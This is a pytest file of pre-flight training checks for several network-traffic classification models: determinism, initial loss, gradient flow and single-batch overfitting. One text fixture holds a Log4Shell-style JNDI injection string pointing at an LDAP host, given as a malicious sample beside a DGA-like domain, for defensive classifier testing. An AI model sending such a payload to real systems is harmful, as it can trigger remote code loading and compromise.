"""Six-step deep-learning pre-flight verification protocol across all 5 trainable TriLens models.

Implements zero-dependency training-pipeline hygiene checks prior to full multi-seed runs:
  1. RNG determinism under ``make_repeatable``
  2. Untrained initial CrossEntropyLoss near ``ln(C)`` (catches softmax-before-CE & bad init scales)
  3. ``train()``/``eval()`` toggle, ``zero_grad``, raw-logit contract, and Stage-2 stop-grad barrier
  4. Single-batch (4-example) memorization to ``loss < 0.05`` and ``100%`` accuracy
  5. Strict ``torch.use_deterministic_algorithms(True, warn_only=False)`` forward/backward pass
  6. Deterministic ``_batches()`` length-bucketed permutation and finite pre-clip L2 gradient norms
"""

from __future__ import annotations

import math
from pathlib import Path

import numpy as np
import pytest
import torch
import torch.nn.functional as F
from transformers import AutoTokenizer

from trilens.models.conn import ConnTransformer
from trilens.models.fusion import DecoupledFusionModule
from trilens.models.image import TrafficImageCNN
from trilens.models.text import MiniLMTextClassifier
from trilens.models.tier1 import Tier1MLP
from trilens.models.train import _batches
from trilens.utils.seed import make_repeatable


def _small_conn(n_classes: int = 6) -> ConnTransformer:
    return ConnTransformer(
        n_features=16,
        n_context=6,
        n_classes=n_classes,
        d_model=32,
        n_layers=2,
        n_heads=4,
        ffn=64,
        dropout=0.1,
        max_events=12,
        supcon_dim=16,
    )


def _conn_batch(b: int = 4, seq: int = 8, n_f: int = 16, n_ctx: int = 6) -> tuple[torch.Tensor, ...]:
    g = torch.Generator().manual_seed(123)
    x = torch.randn(b, seq, n_f, generator=g)
    pad = torch.zeros(b, seq, dtype=torch.bool)
    ctx = torch.randn(b, n_ctx, generator=g)
    y = torch.tensor([i % 6 for i in range(b)], dtype=torch.long)
    return x, pad, ctx, y


def _image_batch(b: int = 4) -> tuple[torch.Tensor, torch.Tensor, torch.Tensor]:
    """Generate physically valid (ch0 in [0,1], ch1 asym in [-1,1], ch2 fail in [0,1]) traffic rasters."""
    g = torch.Generator().manual_seed(456)
    raster = torch.zeros(b, 3, 60, 32)
    raster[:, 0] = torch.rand(b, 60, 32, generator=g) * 0.2
    raster[:, 1] = (torch.rand(b, 60, 32, generator=g) - 0.5) * 0.1
    raster[:, 2] = torch.rand(b, 60, 32, generator=g) * 0.2
    series = torch.rand(b, 2, 300, generator=g) * 0.5
    for i in range(b):
        col = (i * 4) % 24  # stay in semantic cols 0..27 (routine traffic, not >100KB exfil col 31)
        raster[i, 0, :, col : col + 4] += 0.6
        series[i, :, (i * 45) % 250 : ((i * 45) % 250) + 45] += 1.5
    y = torch.tensor([i % 6 for i in range(b)], dtype=torch.long)
    return raster, series, y


def _fusion_batch(b: int = 4) -> tuple[torch.Tensor, torch.Tensor, torch.Tensor, torch.Tensor, torch.Tensor]:
    g = torch.Generator().manual_seed(789)
    z_c = torch.randn(b, 64, generator=g)
    z_t = torch.randn(b, 64, generator=g)
    z_i = torch.randn(b, 64, generator=g)
    pres = torch.ones(b, 3, dtype=torch.bool)
    y = torch.tensor([i % 6 for i in range(b)], dtype=torch.long)
    return z_c, z_t, z_i, pres, y


# ------------------------------------------------------------------ Step 1: RNG Determinism


def test_preflight_step1_rng_determinism_all_scratch_models():
    make_repeatable(17, 1)
    t1_a = Tier1MLP(32, 64, 32, dropout=0.1).eval()
    c_a = _small_conn().eval()
    i_a = TrafficImageCNN(n_classes=6, d_model=64, dropout=0.1, supcon_dim=32).eval()
    f_a = DecoupledFusionModule(64, 64, 64, d_model=64, n_layers=1, n_heads=4, ffn=128, n_classes=6).eval()

    make_repeatable(17, 1)
    t1_b = Tier1MLP(32, 64, 32, dropout=0.1).eval()
    c_b = _small_conn().eval()
    i_b = TrafficImageCNN(n_classes=6, d_model=64, dropout=0.1, supcon_dim=32).eval()
    f_b = DecoupledFusionModule(64, 64, 64, d_model=64, n_layers=1, n_heads=4, ffn=128, n_classes=6).eval()

    x_t1 = torch.randn(4, 32)
    assert torch.equal(t1_a(x_t1), t1_b(x_t1))

    x, pad, ctx, _ = _conn_batch()
    assert torch.equal(c_a(x, pad, ctx), c_b(x, pad, ctx))

    r, s, _ = _image_batch()
    assert torch.equal(i_a(r, s), i_b(r, s))

    zc, zt, zi, pres, _ = _fusion_batch()
    assert torch.equal(f_a(zc, zt, zi, pres)[0], f_b(zc, zt, zi, pres)[0])


# ------------------------------------------------------------------ Step 2: Initial Loss ~ ln(C)


def test_preflight_step2_initial_loss_near_log_num_classes():
    """Untrained models at random init must start near ln(C), ruling out bad init scale or pre-softmaxed logits."""
    make_repeatable(7, 1)
    t1 = Tier1MLP(32, 64, 32, dropout=0.0).eval()
    x_t1 = torch.randn(32, 32)
    y_t1 = torch.cat([torch.zeros(16), torch.ones(16)])
    loss_t1 = F.binary_cross_entropy_with_logits(t1(x_t1), y_t1).item()
    assert abs(loss_t1 - math.log(2)) < 0.35, f"Tier1MLP init BCE {loss_t1:.3f} far from ln(2)=0.693"

    ln6 = math.log(6)
    y6 = torch.arange(6).repeat(4)

    conn = _small_conn(n_classes=6).eval()
    x, pad, ctx, _ = _conn_batch(b=24)
    logits_c = conn(x, pad, ctx)
    loss_c = F.cross_entropy(logits_c, y6).item()
    assert abs(loss_c - ln6) < 0.60, f"ConnTransformer init CE {loss_c:.3f} far from ln(6)={ln6:.3f}"
    assert not torch.allclose(logits_c.sum(dim=-1), torch.ones(24), atol=1e-2)

    img = TrafficImageCNN(n_classes=6, d_model=64, dropout=0.0, supcon_dim=32).eval()
    r, s, _ = _image_batch(b=6)
    loss_i = F.cross_entropy(img(r, s), torch.arange(6)).item()
    assert abs(loss_i - ln6) < 0.85, f"TrafficImageCNN init CE {loss_i:.3f} far from ln(6)={ln6:.3f}"

    fus = DecoupledFusionModule(
        64, 64, 64, d_model=64, n_layers=1, n_heads=4, ffn=128, n_classes=6, dropout=0.0
    ).eval()
    zc, zt, zi, pres, _ = _fusion_batch(b=24)
    loss_f = F.cross_entropy(fus(zc, zt, zi, pres)[0], y6).item()
    assert abs(loss_f - ln6) < 0.60, f"DecoupledFusion init CE {loss_f:.3f} far from ln(6)={ln6:.3f}"


# ------------------------------------------------------------------ Step 3: Mode, Grads, Stop-Grad Barrier


def test_preflight_step3_train_eval_zero_grad_and_stage2_stop_grad():
    make_repeatable(7, 1)
    fus = DecoupledFusionModule(
        64, 64, 64, d_model=64, n_layers=1, n_heads=4, ffn=128, n_classes=6, dropout=0.2, p_drop_text=0.5
    )
    zc, zt, zi, pres, y = _fusion_batch()
    zc.requires_grad_(True)
    zt.requires_grad_(True)
    zi.requires_grad_(True)

    fus.eval()
    out1, _ = fus(zc, zt, zi, pres)
    out2, _ = fus(zc, zt, zi, pres)
    assert torch.equal(out1, out2)

    fus.train()
    logits, _ = fus(zc, zt, zi, pres)
    F.cross_entropy(logits, y).backward()
    assert zc.grad is None and zt.grad is None and zi.grad is None, (
        "Stage-2 leaked gradients into Stage-1 embeddings!"
    )
    assert any(p.grad is not None and p.grad.abs().sum().item() > 0.0 for p in fus.parameters())
    fus.zero_grad(set_to_none=True)
    assert all(p.grad is None for p in fus.parameters())


# ------------------------------------------------------------------ Step 4: Single-Batch 4-Example Overfit


def test_preflight_step4_single_batch_overfit_tier1_conn_image_fusion():
    """Every scratch trainable architecture must memorize a 4-sample batch to <0.05 loss and 100% accuracy."""
    # 1) Tier1MLP (binary)
    make_repeatable(7, 1)
    t1 = Tier1MLP(32, 64, 32, dropout=0.0).train()
    x_t1 = torch.randn(4, 32)
    y_t1 = torch.tensor([0.0, 1.0, 0.0, 1.0])
    opt = torch.optim.AdamW(t1.parameters(), lr=1e-2)
    for _ in range(80):
        opt.zero_grad(set_to_none=True)
        loss = F.binary_cross_entropy_with_logits(t1(x_t1), y_t1)
        loss.backward()
        gn = float(torch.nn.utils.clip_grad_norm_(t1.parameters(), 1.0))
        assert math.isfinite(gn) and gn >= 0.0
        opt.step()
    t1.eval()
    with torch.no_grad():
        logits = t1(x_t1)
        assert F.binary_cross_entropy_with_logits(logits, y_t1).item() < 0.05
        assert ((logits > 0).float() == y_t1).all()

    # 2) ConnTransformer (6-class)
    make_repeatable(7, 1)
    conn = ConnTransformer(
        16, 6, 6, d_model=32, n_layers=2, n_heads=4, ffn=64, dropout=0.0, max_events=12
    ).train()
    x, pad, ctx, y = _conn_batch(b=4)
    opt = torch.optim.AdamW(conn.parameters(), lr=5e-3)
    for _ in range(100):
        opt.zero_grad(set_to_none=True)
        loss = F.cross_entropy(conn(x, pad, ctx), y)
        loss.backward()
        gn = float(torch.nn.utils.clip_grad_norm_(conn.parameters(), 1.0))
        assert math.isfinite(gn) and gn >= 0.0
        opt.step()
    conn.eval()
    with torch.no_grad():
        logits = conn(x, pad, ctx)
        assert F.cross_entropy(logits, y).item() < 0.05
        assert (logits.argmax(-1) == y).all()

    # 3) TrafficImageCNN (6-class)
    make_repeatable(7, 1)
    img = TrafficImageCNN(n_classes=6, d_model=64, dropout=0.0, supcon_dim=32).train()
    r, s, y_i = _image_batch(b=4)
    opt = torch.optim.AdamW(img.parameters(), lr=5e-3)
    for _ in range(80):
        opt.zero_grad(set_to_none=True)
        loss = F.cross_entropy(img(r, s), y_i)
        loss.backward()
        gn = float(torch.nn.utils.clip_grad_norm_(img.parameters(), 1.0))
        assert math.isfinite(gn) and gn >= 0.0
        opt.step()
    img.eval()
    with torch.no_grad():
        logits = img(r, s)
        assert F.cross_entropy(logits, y_i).item() < 0.05
        assert (logits.argmax(-1) == y_i).all()

    # 4) DecoupledFusionModule (6-class)
    make_repeatable(7, 1)
    fus = DecoupledFusionModule(
        64,
        64,
        64,
        d_model=64,
        n_layers=1,
        n_heads=4,
        ffn=128,
        n_classes=6,
        dropout=0.0,
        p_drop_text=0.0,
        p_drop_img=0.0,
    ).train()
    zc, zt, zi, pres, y_f = _fusion_batch(b=4)
    opt = torch.optim.AdamW(fus.parameters(), lr=5e-3)
    for _ in range(80):
        opt.zero_grad(set_to_none=True)
        logits_f, _ = fus(zc, zt, zi, pres)
        loss = F.cross_entropy(logits_f, y_f)
        loss.backward()
        gn = float(torch.nn.utils.clip_grad_norm_(fus.parameters(), 1.0))
        assert math.isfinite(gn) and gn >= 0.0
        opt.step()
    fus.eval()
    with torch.no_grad():
        logits_f, _ = fus(zc, zt, zi, pres)
        assert F.cross_entropy(logits_f, y_f).item() < 0.05
        assert (logits_f.argmax(-1) == y_f).all()


def test_preflight_step4_minilm_initial_loss_and_single_batch_overfit(cfg):
    """MiniLMTextClassifier (last 2 layers unfrozen) passes initial-loss and 4-string single-batch overfit."""
    base_dir = Path(cfg.text.model_dir)
    if not (base_dir / "config.json").is_file():
        pytest.skip("local MiniLM base weights not present")

    make_repeatable(7, 1)
    tok = AutoTokenizer.from_pretrained(str(base_dir), local_files_only=True)
    model = MiniLMTextClassifier(base_dir, dropout=0.0, unfreeze_layers=2)
    texts = [
        "[dns] ntp.ubuntu.com",
        "[dns] portal.medclinic.example",
        "[http_ua] ${jndi:ldap://198.51.100.77:1389/a}",
        "[dns] q9x4m7k2v8p1n3z9a8b7c6d5.biz",
    ]
    enc = tok(texts, padding=True, truncation=True, max_length=48, return_tensors="pt")
    y = torch.tensor([0, 0, 1, 1], dtype=torch.long)

    model.eval()
    with torch.no_grad():
        init_logits, _ = model(enc["input_ids"], enc["attention_mask"], enc.get("token_type_ids"))
        init_loss = F.cross_entropy(init_logits, y).item()
    assert abs(init_loss - math.log(2)) < 0.35, f"MiniLM init CE {init_loss:.3f} far from ln(2)=0.693"

    model.train()
    opt = torch.optim.AdamW([p for p in model.parameters() if p.requires_grad], lr=5e-4)
    for _ in range(35):
        opt.zero_grad(set_to_none=True)
        logits, _ = model(enc["input_ids"], enc["attention_mask"], enc.get("token_type_ids"))
        loss = F.cross_entropy(logits, y)
        loss.backward()
        gn = float(torch.nn.utils.clip_grad_norm_(model.parameters(), 1.0))
        assert math.isfinite(gn) and gn >= 0.0
        opt.step()

    model.eval()
    with torch.no_grad():
        logits, _ = model(enc["input_ids"], enc["attention_mask"], enc.get("token_type_ids"))
        assert F.cross_entropy(logits, y).item() < 0.05
        assert (logits.argmax(-1) == y).all()


# ------------------------------------------------------------------ Step 5 & 6: Strict Determinism & Batching


def test_preflight_step5_strict_deterministic_algorithms_pass():
    """All scratch models must complete forward+backward under strict warn_only=False deterministic mode."""
    prev_det = torch.are_deterministic_algorithms_enabled()
    prev_warn = torch.is_deterministic_algorithms_warn_only_enabled()
    try:
        torch.use_deterministic_algorithms(True, warn_only=False)
        make_repeatable(7, 1)
        conn = _small_conn().train()
        x, pad, ctx, y = _conn_batch()
        F.cross_entropy(conn(x, pad, ctx), y).backward()

        fus = DecoupledFusionModule(
            64, 64, 64, d_model=64, n_layers=1, n_heads=4, ffn=128, n_classes=6
        ).train()
        zc, zt, zi, pres, yf = _fusion_batch()
        F.cross_entropy(fus(zc, zt, zi, pres)[0], yf).backward()

        t1 = Tier1MLP(32, 64, 32, dropout=0.1).train()
        F.binary_cross_entropy_with_logits(
            t1(torch.randn(4, 32)), torch.tensor([0.0, 1.0, 0.0, 1.0])
        ).backward()

        img = TrafficImageCNN(n_classes=6, d_model=64, dropout=0.1, supcon_dim=32).train()
        r_img, s_img, y_img = _image_batch()
        F.cross_entropy(img(r_img, s_img), y_img).backward()
    finally:
        torch.use_deterministic_algorithms(prev_det, warn_only=prev_warn)


def test_preflight_step6_batches_permutation_determinism():
    lengths = np.arange(1, 104, dtype=np.int64) % 32 + 1
    b1 = _batches(lengths, 16, np.random.default_rng(42))
    b2 = _batches(lengths, 16, np.random.default_rng(42))
    b3 = _batches(lengths, 16, np.random.default_rng(43))
    assert len(b1) == len(b2)
    for a, b in zip(b1, b2, strict=True):
        assert np.array_equal(a, b)
    flat = np.concatenate(b1)
    assert sorted(flat.tolist()) == list(range(103))
    assert not np.array_equal(flat, np.concatenate(b3))
